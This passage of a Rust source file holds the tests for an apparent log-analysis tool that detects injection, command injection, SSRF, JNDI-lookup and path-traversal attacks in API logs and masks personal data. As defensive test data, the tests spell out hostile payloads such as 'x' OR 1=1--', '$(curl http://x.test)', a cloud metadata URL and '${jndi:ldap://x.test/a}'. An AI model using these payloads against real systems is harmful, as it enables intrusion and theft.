        value.chars().skip(count - keep).collect::<String>()
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn token(header: &str, claims: &str) -> String {
        let e = base64::engine::general_purpose::URL_SAFE_NO_PAD;
        format!("{}.{}.sig", e.encode(header), e.encode(claims))
    }

    fn call(method: &str, path: &str, query: &str, status: i64) -> Call {
        build_call(0, 0, method, path, query, status)
    }

    #[test]
    fn injection_is_found_but_names_with_apostrophes_are_not() {
        for bad in [
            "x' OR 1=1--",
            "a@b.c' or 'a'='a",
            "'; drop table t",
            "1 UNION/**/SELECT 1",
            "x') and (select 1)=1",
            "x' or name eq 'y",
            "x'\tand a ne 'b",
        ] {
            assert!(injection_reason(bad).is_some(), "{bad}");
        }
        for good in [
            "O'Reilly",
            "D'Angelo and Sons",
            "Smiths' and Co",
            "the clients' or users",
            "union street",
            "a@b.com",
        ] {
            assert!(injection_reason(good).is_none(), "{good}");
        }
    }

    #[test]
    fn odata_injection_is_told_apart_from_sql() {
        assert!(uses_odata(&call(
            "GET",
            "/A/B",
            "?email=x'+or+contains(name,'a')+or+a+eq+'b",
            200
        )));
        assert!(!uses_odata(&call(
            "GET",
            "/A/B",
            "?email=x'+or+'1'='1",
            200
        )));
        assert!(!uses_odata(&call("GET", "/A/B", "?q=a+eq+b", 200)));
    }

    #[test]
    fn double_encoded_attacks_are_decoded() {
        assert_eq!(
            call("GET", "/Api/File", "?p=%252e%252e%252fweb", 400).attack,
            Some("Path traversal")
        );
        assert_eq!(
            call("GET", "/.git/config", "", 404).attack,
            Some("Scanner path")
        );
        assert_eq!(
            call("GET", "/Api/Crm/Client", "?crmNo=12", 200).attack,
            None
        );
    }

    #[test]
    fn new_attack_signs_are_found_and_ordinary_values_are_not() {
        let sign = |query: &str| call("GET", "/Api/Fetch", query, 200).attack;
        for (query, want) in [
            ("?host=a.com;whoami", COMMAND),
            ("?host=a.com%26%26cat%20/etc/hosts", COMMAND),
            ("?host=$(curl%20http://x.test)", COMMAND),
            ("?host=a|powershell%20-enc%20AAAA", COMMAND),
            ("?u=http://169.254.169.254/latest/meta-data", INTERNAL_URL),
            ("?u=file:///c:/secret.txt", INTERNAL_URL),
            ("?u=http://10.1.2.3:8080/admin", INTERNAL_URL),
            ("?u=http://2130706433/", INTERNAL_URL),
            ("?q=${jndi:ldap://x.test/a}", LOOKUP),
            ("?q=${${lower:j}ndi:ldap://x.test/a}", LOOKUP),
        ] {
            assert_eq!(sign(query), Some(want), "{query}");
        }
        for query in [
            "?name=O'Reilly",
            "?u=https://www.example.com/page?id=1",
            "?returnUrl=http://localhost:4200/home",
            "?q=salt; curl your hair & sleep well",
            "?q=Smith & Sons | Attorneys",
            "?q=eat; sleep well",
            "?q=whoamix;whoamix",
            "?price=${amount}",
            "?ip=10.1.2.3",
        ] {
            assert_eq!(sign(query), None, "{query}");
        }
    }

    fn blackbox(collection: &str, extra: &str) -> String {
        format!(
            "{{\"Timestamp\":\"2026-01-05T04:00:00Z\",\"Level\":\"Information\",\"TraceId\":\"t1\",\"MessageTemplate\":\"x\",\"Properties\":{{\"Collection\":\"{collection}\",\"RequestMethod\":\"POST\",\"RequestPath\":\"/A/User/Save\"{extra}}}}}"
        )
    }

    fn calls(lines: &[String]) -> Vec<Call> {
        collect_calls(
            &crate::parse::parse_ndjson(&lines.join("\n"), std::path::Path::new("t.json"), 0)
                .entries,
        )
    }

    fn with_body(body: Value) -> Call {
        calls(&[blackbox(
            "api_requests",
            &format!(",\"StatusCode\":200,\"RequestBody\":{body}"),
        )])
        .remove(0)
    }

    #[test]
    fn body_attacks_name_the_field_and_never_keep_secrets() {
        let c = with_body(serde_json::json!(
            r#"{"user":{"email":"x' or 1=1--"},"password":"hunter2' or 1=1--","otpCode":"123456"}"#
        ));
        assert_eq!(
            (c.attack, c.attack_field.as_deref()),
            (Some(INJECTION), Some("user.email"))
        );
        assert!(c
            .body_fields
            .iter()
            .all(|(_, v)| !v.contains("hunter2") && !v.contains("123456")));

        let c = with_body(serde_json::json!("name=a%3Bwhoami&pwd=x"));
        assert_eq!(
            (c.attack, c.attack_field.as_deref()),
            (Some(COMMAND), Some("name"))
        );
        assert_eq!(c.body_fields.len(), 1);

        let c = with_body(serde_json::json!({"jane@example.com": "${jndi:ldap://x}"}));
        assert_eq!(
            c.attack_field.as_deref(),
            Some("(other)"),
            "a name from the client can hold client data"
        );

        let c = with_body(serde_json::json!(r#"{"q":"1 union select 1", broken"#));
        assert_eq!(
            (c.attack, c.attack_field.as_deref()),
            (Some(INJECTION), Some(""))
        );
    }

    #[test]
    fn ordinary_body_text_is_not_an_attack() {
        for text in [
            "O'Reilly",
            "He said \"yes\" and (maybe) left",
            "the 'old' one; then the new one",
            "'quoted' -- and then more text",
            "<p style='font-family:\"Arial\";'>Hi</p>",
            "{\"a\":\"b\",\"c\":\"d\"}",
            "Terms & conditions; see http://www.example.com",
        ] {
            assert_eq!(
                with_body(serde_json::json!({ "comment": text })).attack,
                None,
                "{text}"
            );
        }
    }

    #[test]
    fn body_evidence_survives_when_the_file_log_has_the_same_request() {
        let file = blackbox("", ",\"StatusCode\":200");
        let both = blackbox("api_requests", ",\"StatusCode\":200,\"ClientIp\":\"203.0.113.5\",\"RequestBody\":\"{\\\"userId\\\":\\\"U-9\\\",\\\"note\\\":\\\"${jndi:x}\\\"}\"");
        let found = calls(&[file, both]);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].attack, Some(LOOKUP));
        assert_eq!(
            found[0].records,
            vec![Record {
                kind: RecordKind::User,
                value: "u-9".into()
            }]
        );
        assert_eq!(found[0].ip.ip(), Some("203.0.113.5"));
        assert!(
            found[0].params.is_empty(),
            "Cloudflare compares these with the URL"
        );
    }

    #[test]
    fn calls_the_api_makes_itself_are_not_blamed_on_a_client() {
        let line = blackbox("api_requests", ",\"EventCategory\":\"outbound_http\",\"StatusCode\":200,\"RequestBody\":\"{\\\"q\\\":\\\"x' or 1=1--\\\"}\"");
        let c = &calls(&[line])[0];
        assert!(c.outgoing && c.attack.is_none() && c.body_fields.is_empty());
    }

    #[test]
    fn security_events_join_their_request_or_stand_alone() {
        let event = |kind: &str| {
            blackbox("security_events", &format!(",\"Operation\":\"{kind}\",\"ClientIp\":\"203.0.113.5\",\"UserAgent\":\"sqlmap/1.8\""))
        };
        let joined = calls(&[
            blackbox("api_requests", ",\"StatusCode\":401"),
            event("authentication.failed"),
            event("authentication.success"),
        ]);
        assert_eq!(joined.len(), 1);
        assert_eq!(joined[0].security, vec!["authentication.failed"]);
        assert_eq!(
            (joined[0].ip.ip(), joined[0].scanner, joined[0].status),
            (Some("203.0.113.5"), Some("sqlmap"), 401)
        );

        let alone = calls(&[
            event("authorization.permit"),
            event("account.takeover"),
            event("jane@example.com"),
        ]);
        assert_eq!(
            alone.len(),
            1,
            "both belong to one trace, and a permit is ordinary"
        );
        assert_eq!(
            (alone[0].status, alone[0].security.clone()),
            (0, vec!["account.takeover".to_string(), "unnamed".into()])
        );
    }

    #[test]
    fn otp_steps_and_accounts_are_read() {
        let step = |path: &str| call("POST", path, "", 200).otp_step();
        assert_eq!(step("/Auth/Account/ResendOtpSms"), Some(OtpStep::Send));
        assert_eq!(step("/Auth/Account/LoginVerifyOtp"), Some(OtpStep::Check));
        assert_eq!(step("/Auth/Account/GetOtpDeliveryChannel"), None);
        assert_eq!(
            call("POST", "/A/Login", "?username=Jane&clientId=web", 400).account(),
            Some((RecordKind::Email, "jane"))
        );
        assert_eq!(
            call("POST", "/A/Login", "?clientId=web", 400).account(),
            None
        );
    }

    #[test]
    fn field_spellings_map_to_one_record() {
        let a = call("GET", "/A/Portfolio/Dashboard", "?crmNumber=ABC1", 200);
        let b = call("GET", "/A/Portfolio/Dashboard", "?crmno=abc1", 200);
        assert_eq!(a.records, b.records);
        assert!(call("GET", "/A/B", "?crmNo=null&userId=", 200)
            .records
            .is_empty());
        assert!(call("GET", "/A/B", "?email=x'+or+1=1--", 200)
            .records
            .is_empty());
    }

    #[test]
    fn token_claims_are_read_without_keeping_the_token() {
        let t = token(
            r#"{"alg":"none"}"#,
            r#"{"http://schemas.xmlsoap.org/ws/claims/nameidentifier":"U-1","http://x/claims/role":["Admin","Admin"]}"#,
        );
        let read = call(
            "POST",
            "/A/Auth/TokenAuthenticate",
            &format!("?token={t}"),
            200,
        )
        .token
        .unwrap();
        assert_eq!(read.user.as_deref(), Some("u-1"));
        assert_eq!(read.roles, vec!["Admin"]);
        assert!(read.unsigned);
        assert!(read_token("not-a-token").is_none());
    }

    #[test]
    fn user_is_read_from_the_error_text_of_the_same_request() {
        let line = |props: &str, message: &str| {
            format!(
            "{{\"Timestamp\":\"2026-01-05T04:00:00Z\",\"Level\":\"Error\",\"MessageTemplate\":\"{message}\",\"Properties\":{{\"RequestId\":\"r1\"{props}}}}}"
        )
        };
        let text = [
            line(
                "",
                "<b>Path</b>: /A/B<br><b>User</b>: U-7<br><b>Host</b>: web",
            ),
            line(
                ",\"RequestMethod\":\"GET\",\"RequestPath\":\"/A/B\",\"StatusCode\":500",
                "HTTP",
            ),
        ]
        .join("\n");
        let entries = crate::parse::parse_ndjson(&text, std::path::Path::new("t.json"), 0).entries;
        assert_eq!(collect_calls(&entries)[0].user.as_deref(), Some("u-7"));
    }

    #[test]
    fn routes_are_classified_by_what_they_do() {
        let effect = |m: &str, p: &str| call(m, p, "", 200).effect;
        assert_eq!(effect("POST", "/A/Auth/TokenAuthenticate"), Effect::Login);
        assert_eq!(effect("POST", "/A/Auth/Account/Login"), Effect::Login);
        assert_eq!(effect("GET", "/A/Admin/LoginAnalysis"), Effect::Other);
        assert_eq!(effect("POST", "/A/Admin/AddUserRoles"), Effect::ChangeRole);
        assert_eq!(
            effect("POST", "/A/Auth/UpdateUserEmail"),
            Effect::ChangeEmail
        );
        assert_eq!(
            effect("POST", "/A/Admin/ResetPasswordTemp"),
            Effect::ChangePassword
        );
        assert_eq!(effect("POST", "/A/Admin/Edituser"), Effect::ChangeAccount);
        // Changes sent as GET still count as changes.
        assert_eq!(
            effect("GET", "/A/Admin/DelinkProfile"),
            Effect::ChangeAccount
        );
        assert_eq!(effect("POST", "/A/Admin/InsertUserActivity"), Effect::Other);
        assert_eq!(effect("GET", "/A/Auth/LinkedCrmAccounts"), Effect::ReadData);
        assert_eq!(
            effect("GET", "/A/Portfolio/IsShowPortfolioTab"),
            Effect::Other
        );
        assert_eq!(
            effect("GET", "/A/Admin/getWebsiteFaqByCategory"),
            Effect::Other
        );
    }

    #[test]
    fn masks_keep_rows_distinguishable() {
        let r = |kind, value: &str| Record {
            kind,
            value: value.into(),
        };
        assert_eq!(
            mask_record(&r(RecordKind::Email, "jane@example.com")),
            "j***@example.com"
        );
        assert_eq!(mask_record(&r(RecordKind::Client, "123456789")), "***789");
        assert_eq!(
            mask_record(&r(RecordKind::IdNumber, "8001015009087")),
            "[id number]"
        );
        assert_eq!(mask_tail("ab"), "***");
    }
}
